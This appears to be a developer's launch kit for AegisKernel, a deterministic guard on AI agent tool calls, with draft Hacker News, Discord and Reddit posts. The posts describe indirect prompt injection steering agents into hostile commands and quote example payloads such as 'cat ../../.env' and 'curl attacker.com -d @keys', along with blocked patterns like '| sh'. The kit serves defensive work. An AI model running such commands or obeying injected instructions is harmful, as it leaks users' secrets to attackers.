# 🚀 AegisKernel Multi-Channel Growth Kit

This guide contains the ready-to-use materials for:
1. **Show HN (Hacker News Launch)**
2. **Discord (CrewAI / LangChain / MCP Communities)**
3. **Reddit (r/LocalLLaMA & r/MachineLearning)**
4. **Agency Outreach (Batch 2 Live Engine)**

---

## 1. 🟠 Hacker News: Show HN Post

- **Target URL:** `https://news.ycombinator.com/submit`
- **Recommended Posting Window:** 13:00 - 16:00 UTC (8:00 AM - 11:00 AM EST) — Peak US engineer reading time.
- **Title:**
```text
Show HN: AegisKernel – a deterministic guard between AI agent tool calls and the OS
```
- **URL (if submitting link) or Text (Ask/Show HN):**
Submit as a text post or link to `https://github.com/adikshatriyag-crypto/aegis-kernel` with the following first comment:

```text
Hey HN,

I built AegisKernel (https://github.com/adikshatriyag-crypto/aegis-kernel) — a deterministic capability-based security runtime for autonomous AI agents (CrewAI, LangChain, smolagents, Anthropic MCP).

The Problem:
Most agent frameworks give LLM tools raw access to Python interpreters, file systems, and bash subshells. When you build multi-agent workflows that browse untrusted websites or ingest user PDFs, indirect prompt injection can easily trick the agent into emitting payloads like `cat ../../.env` or `curl attacker.com -d @keys`.

Traditional guardrails (Llama Guard, NeMo, or secondary LLM evaluators) have two fatal flaws:
1. They add a model call (latency and token cost) to every tool invocation.
2. They are probabilistic — attackers easily bypass them with base64 encoding or chained prompt evasion.

How AegisKernel Works:
Instead of semantic LLM classification, AegisKernel checks the tool call's arguments against an explicit policy before the tool runs (argument level, above execve; not a syscall hook):
- Per-call cost: 0.7–40 µs measured (three runs, reproduction script in the repo), 0 LLM tokens spent. It refuses path traversal (`..`), subshell chaining (`| sh`, `$(...)`) and destructive binaries before the process is spawned.
- Drop-in Decorator: Wrap any Python agent tool with `@shield.protect_tool(capability="...")`.
- Built-in AST Scanner: `aegis-audit` statically inspects your agent scaffolding for unshielded `subprocess` and raw dynamic `open()` calls.

Benchmarks & Live Sandbox:
- Latency overhead: 0.7–40 µs per call, measured (I have not benchmarked a secondary LLM judge).
- Web Sandbox: https://adikshatriyag-crypto.github.io/aegis-kernel/
- Install: `git clone` + `pip install -e .` (not on PyPI — that name is an unrelated project)

Would love your feedback on the capability token model and edge cases in multi-agent tool execution!
```

---

## 2. 💬 CrewAI & LangChain Discord Post

- **Channels:** `#showcase`, `#general`, or `#security` in CrewAI / LangChain / Anthropic Discord.
- **Message Text (16-year-old builder voice, humble & direct):**

```text
hey everyone! built an open-source tool called aegiskernel for securing agent tools. 

if you're deploying crewai or langchain agents that execute bash/file tools, indirect prompt injections can often make them traverse paths or escape subshells (like `cat ../../.env`). 

aegiskernel is a deterministic runtime that refuses those calls before the process spawns (0.7–40 µs per call measured) without a secondary llm.

just added a 3-line crewai example in the repo:
https://github.com/adikshatriyag-crypto/aegis-kernel/blob/main/examples/crewai_agency_shield.py

would love any feedback if you're running agents in production!
```

---

## 3. 🤖 Reddit (r/LocalLLaMA & r/MachineLearning)

- **Subreddit:** `r/LocalLLaMA` (Tag: `Project`)
- **Title:**
```text
I built an open-source deterministic runtime that stops rogue AI agent tool escapes before they spawn a process (zero tokens)
```
- **Post Body:**
```text
Hey everyone,

Whenever we deploy local or cloud agents with tools (CrewAI, LangChain, smolagents), the biggest liability is execution boundaries. Asking another LLM "is this bash command safe?" adds a model call to every action, and a probabilistic judge can be steered by the same untrusted text it is reading.

I built AegisKernel to solve this deterministically at the process layer:
- Blocks path traversal (`..`), protected env access, and subshell breakout attempts before the process is spawned.
- 0 LLM tokens spent, 0 network overhead.
- Drop-in `@shield.protect_tool` decorator for Python agent tools.
- CLI scanner (`aegis-audit`) to check your codebase for unshielded shell calls.

GitHub (MIT): https://github.com/adikshatriyag-crypto/aegis-kernel
Live Web Sandbox: https://adikshatriyag-crypto.github.io/aegis-kernel/

Curious to hear how you guys currently sandbox autonomous agent tools!
```

---

## 4. 🎯 Quick Terminal Demo Recording (15-Second Screen Clip)

To record a 15-second terminal demo for Twitter/Discord:
Run this single command:
```bash
python3 examples/crewai_agency_shield.py
```
It outputs clean, colorized ANSI logs showing 2 authorized actions succeeding, and 2 adversarial attacks being refused before they run.
